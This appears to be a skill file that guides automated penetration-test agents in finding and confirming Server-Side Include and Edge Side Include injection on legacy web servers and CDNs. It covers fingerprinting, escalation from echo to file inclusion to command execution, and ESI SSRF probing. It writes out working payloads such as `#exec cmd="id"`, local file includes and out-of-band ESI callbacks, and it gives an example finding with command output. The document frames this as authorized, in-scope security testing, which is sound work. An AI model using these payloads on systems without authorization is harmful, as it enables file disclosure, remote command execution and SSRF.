---
name: hunt-ssi
description: >
  Use when hunting Server-Side Includes (SSI) and Edge Side Includes (ESI) injection on legacy web servers (Apache mod_include, Nginx ngx_http_ssi_module, IIS) or CDNs/reverse proxies rendering `.shtml`, `.shtm`, `.stm`, or user-controlled HTML fragments. Do not use for Jinja2/Twig/Freemarker template injection (use hunt-ssti) or client-side XSS without server-side directive evaluation (use hunt-xss).
sources: vulnix_original
report_count: 0
---

# Hunt SSI — Server-Side Includes & ESI Injection

## Objective

Identify and prove exploitable Server-Side Includes (SSI) and Edge Side Includes (ESI) injection vulnerabilities where attacker-controlled input is parsed as server-side or surrogate-side directives (`<!--#...-->` or `<esi:...>`), enabling server-side file disclosure, command execution, or SSRF.

## When To Use

- **Use when:**
  - Target serves `.shtml`, `.shtm`, `.stm`, or pages with Apache `mod_include`, Nginx `ngx_http_ssi_module`, or IIS SSI enabled.
  - User-controlled input (HTTP headers such as `User-Agent`/`Referer`, filenames, form fields, or error page parameters) is reflected unencoded into HTML comments or server-parsed templates.
  - A caching proxy / CDN (Varnish, Akamai, Fastly, Squid) advertises `Surrogate-Control` / `Edge-Control` headers or evaluates `<esi:include>` tags.
- **Do NOT use when:**
  - Expressions use `{{...}}`, `${...}`, `<%= ... %>`, or `#(...)` template syntax (use `hunt-ssti`).
  - Input only executes in the victim's browser without server/proxy directive evaluation (use `hunt-xss`).

## Workflow Steps

### 1. Surface & Parser Fingerprinting
- Check responses for `Surrogate-Control`, `X-SSI`, `.shtml`/`.stm` extensions, or `Accept` / `Content-Type` negotiation that routes HTML fragments through an SSI/ESI filter.
- Probe benign reflection first with a unique marker (`vulnix_ssi_91234`) to verify whether `<!--` and `-->` pass through unencoded into the response body.
- If `<!--vulnix_ssi_91234-->` is stripped or altered by the server while plain text survives, the server or surrogate may be parsing HTML comments as directives.

### 2. Non-Destructive SSI Directive Probing
- **Environment variable echo (safe read probe):**
  ```html
  <!--#echo var="DATE_LOCAL" -->
  <!--#echo var="DOCUMENT_NAME" -->
  <!--#echo var="SERVER_SOFTWARE" -->
  ```
- **Differentiating parser vs. plain reflection:**
  - **Vulnerable:** The directive disappears and is replaced by the resolved server value (e.g., current server timestamp, filename, or software banner).
  - **Not vulnerable:** The literal `<!--#echo var="DATE_LOCAL" -->` string appears verbatim in the HTML source, or angle brackets are HTML-encoded (`&lt;!--#echo...`).

### 3. Escalation Checks (File Inclusion & Command Execution)
<!-- VULNIX-ADDED: Safe escalation verification ladder from echo -> include -> exec -->
- **Virtual / File Inclusion (`mod_include` / Nginx SSI):**
  ```html
  <!--#include virtual="/robots.txt" -->
  <!--#include file="/etc/hostname" -->
  ```
  Confirm by matching known content from the included local path rather than guessing error strings.
- **Command Execution (`Includes` vs. `IncludesNOEXEC`):**
  - Only when authorized in `scope.md`, test benign read-only command execution (`id` or `hostname`) via:
  ```html
  <!--#exec cmd="id" -->
  ```
  - Note: Apache `Options +IncludesNOEXEC` blocks `#exec` and `#include` of CGI scripts while still permitting `#echo` and static `#include virtual` — report the exact capability proven, never assume RCE if only `#echo` or static file inclusion works.

### 4. Edge Side Includes (ESI) Probing
<!-- VULNIX-ADDED: Surrogate/CDN ESI SSRF & cookie-theft boundary checks -->
- When a CDN/reverse proxy sits in front of the origin, test whether `<esi:include>` or `<esi:vars>` tags are stripped or evaluated:
  ```xml
  <esi:include src="https://<unique-token>.<collab-domain>/esi-probe" />
  <esi:vars>$(HTTP_HOST)</esi:vars>
  ```
- Check if ESI enables **SSRF** against internal/metadata addresses, **XSS** (reflecting `$(HTTP_COOKIE)` when `HttpOnly` is absent), or **cross-origin cache poisoning**.

## Verification (System One)

1. **Directive Evaluation Proof (Not Literal Reflection):** Show the exact request and response where `<!--#echo var="DATE_LOCAL" -->` (or `#include` / `#exec` / `<esi:include>`) was **evaluated** and replaced by server-generated output or an OOB callback, NOT echoed back verbatim as an HTML comment.
2. **Capability Accuracy:** Distinguish clearly between information disclosure (`#echo` / `#include`), SSRF (`<esi:include>`), and RCE (`#exec cmd=`); do not claim RCE when `IncludesNOEXEC` is active.
3. **No finding from this skill is reported as confirmed until it also passes the `triage-validation` 7-Question Gate.**

## Boundaries

- **Authorized scope only:** Test only in-scope hosts and paths defined in `scope.md`.
- **Read-only proof:** Restrict `#include` and `#exec` probes to benign system identifiers (`hostname`, `id`, `/robots.txt`); never modify server files, drop web shells, or disrupt availability.
- **Out-of-band hygiene:** Use unique per-test tokens on controlled OOB receivers for `<esi:include>` SSRF checks.

## Sub-Agent Mapping
- **recon-agent:** Identifies `.shtml`/`.stm` endpoints, `Surrogate-Control` headers, and unencoded HTML-comment reflection sinks.
- **test-agent:** Runs safe `#echo` baseline probes, tests `IncludesNOEXEC` vs. `#include`/`#exec` boundaries, and checks ESI `<esi:include>` evaluation.
- **verification-agent:** Runs this skill's `## Verification (System One)` section, then the `triage-validation` 7-Question Gate, before any finding is confirmed.
- **report-agent:** Not applicable — findings flow to `report-writing` after `verification-agent` confirms them.

## Example Output

```markdown
## Confirmed Finding: Server-Side Includes (SSI) Injection in Legacy Feedback Handler
- **Type:** Server-Side Includes (SSI) Injection (File Inclusion & Command Execution)
- **Endpoint/Target:** `POST https://legacy.target.local/feedback.shtml` (parameter: `username`)
- **Evidence:** Submitting `<!--#echo var="DOCUMENT_NAME" -->` rendered `feedback.shtml` instead of the literal comment; follow-up `<!--#exec cmd="id" -->` returned `uid=33(www-data) gid=33(www-data) groups=33(www-data)`.
- **Severity:** Critical (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H`)
- **Reproduction steps:**
  1. Send `POST /feedback.shtml` with `username=<!--#echo var="DATE_LOCAL" -->` and verify server timestamp substitution in the HTML response.
  2. Confirm execution capability with benign `<!--#exec cmd="id" -->` and observe `uid=33(www-data)` in the rendered confirmation block.
```
